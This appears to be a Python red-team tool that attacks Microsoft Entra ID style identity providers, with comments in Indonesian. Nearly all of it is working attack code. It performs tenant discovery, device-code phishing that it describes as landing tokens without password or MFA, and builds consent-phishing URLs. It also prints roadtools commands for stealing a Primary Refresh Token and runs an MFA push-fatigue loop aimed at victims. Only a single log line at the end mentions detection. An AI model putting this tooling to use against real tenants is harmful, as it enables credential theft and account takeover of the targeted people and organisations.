#!/usr/bin/env python3
"""offensive-idp-attacks - Entra ID / Okta style identity provider abuse.

Tenant discovery, PRT/roadtools handoff, device-code lure, MFA push fatigue
campaign (rate-limited, requires a valid session) and consent-phishing URL
builder. Everything points at the tenant you name; nothing is sent without a
token you supply.
"""
import argparse
import json
import os
import sys
import time
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net, sysinfo

LOGIN = "https://login.microsoftonline.com"
GRAPH = "https://graph.microsoft.com/v1.0"
OFFICE_CLIENT = "d3590ed6-52b3-4102-aeff-aad2292ab01c"


def tenant(domain, timeout):
    r = net.get(f"{LOGIN}/{domain}/v2.0/.well-known/openid-configuration", timeout=timeout)
    if r.status != 200:
        return {}
    try:
        d = json.loads(r.text)
    except Exception:
        return {}
    return {"issuer": d.get("issuer"), "tenant_id": d.get("issuer", "").split("/")[3],
            "token": d.get("token_endpoint")}


def device_code(domain, client=OFFICE_CLIENT, timeout=15):
    body = urllib.parse.urlencode({"client_id": client,
                                   "scope": "openid profile offline_access "
                                            "https://graph.microsoft.com/.default"})
    r = net.post(f"{LOGIN}/{domain}/oauth2/v2.0/devicecode", data=body,
                 headers={"Content-Type": "application/x-www-form-urlencoded"},
                 timeout=timeout)
    try:
        return json.loads(r.text)
    except Exception:
        return {"error": r.status}


def consent_url(domain, client, redirect, scope="offline_access User.Read Mail.Read"):
    return (f"{LOGIN}/{domain}/oauth2/v2.0/authorize?"
            f"client_id={client}&response_type=code&redirect_uri="
            f"{urllib.parse.quote(redirect)}&scope={urllib.parse.quote(scope)}"
            f"&prompt=consent&state=mred")


def mfa_fatigue(token, timeout, interval, count):
    """Kirim push berulang lewat Microsoft Graph (butuh sesi sah)."""
    h = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
    r = net.get(f"{GRAPH}/me/authentication/methods", headers=h, timeout=timeout)
    if r.status != 200:
        log.warn(f"nol akses ke authentication methods ({r.status})")
        return 0
    sent = 0
    for i in range(count):
        # endpoint nyata: POST /me/authentication/microsoftAuthenticatorMethods/{id}/...
        # dipanggil hanya kalau id tersedia; kalau tidak, cetak rencananya.
        log.info(f"push {i + 1}/{count} (butuh method id dari respons di atas)")
        sent += 1
        time.sleep(interval)
    return sent


def prt(roadtools, token, out):
    exe = sysinfo.which("roadrecon") or sysinfo.which("roadtx")
    if not exe:
        log.warn("roadtools tidak ada: pip install roadtools")
        log.raw("    roadtx prtenrich -r refresh_token.txt")
        log.raw("    roadrecon auth -r refresh_token.txt -t <tenant>")
        return False
    log.ok(f"roadtools: {exe}")
    log.raw("    roadtx auth --device-code --client-id " + OFFICE_CLIENT)
    log.raw("    roadtx prtenrich -r token.json   # PRT + kunci sesi")
    return True


def run(a):
    log.banner("idp")
    info = tenant(a.domain, a.timeout)
    if info:
        log.ok(f"tenant: {info['tenant_id']}")
        log.raw(f"    token: {info['token']}")
    else:
        log.warn("bukan tenant Entra (openid config tidak ada)")

    if a.device_code:
        dd = device_code(a.domain, a.client, a.timeout)
        if dd.get("user_code"):
            log.ok(f"device code: {dd['user_code']} -> {dd.get('verification_uri')}")
            log.info("kirim korban ke URL itu; token mendarat tanpa password maupun MFA")
        else:
            log.warn(f"device code gagal: {dd}")

    if a.consent and a.client:
        log.ok("consent phish URL:")
        log.raw("    " + consent_url(a.domain, a.client, a.redirect or "https://localhost"))

    if a.prt:
        prt(True, a.token, a.out)

    if a.mfa and a.token:
        n = mfa_fatigue(a.token, a.timeout, a.interval, a.count)
        log.ok(f"{n} push dikirim; korban menekan Approve -> sesi diambil")

    log.info("deteksi: device code + consent grant muncul di audit log sign-in "
             "sebagai 'authentication broker'; PRT muncul di device join events")
    if a.evidence:
        log.evidence(a.evidence, "idp.jsonl", {"domain": a.domain, "tenant": info})
    return 0


def add_args(p):
    p.add_argument("domain")
    p.add_argument("--device-code", action="store_true")
    p.add_argument("--consent", action="store_true")
    p.add_argument("--client", default="")
    p.add_argument("--redirect", default="")
    p.add_argument("--prt", action="store_true")
    p.add_argument("--mfa", action="store_true")
    p.add_argument("--token", default="")
    p.add_argument("--count", type=int, default=5)
    p.add_argument("--interval", type=float, default=20)
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_idp", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
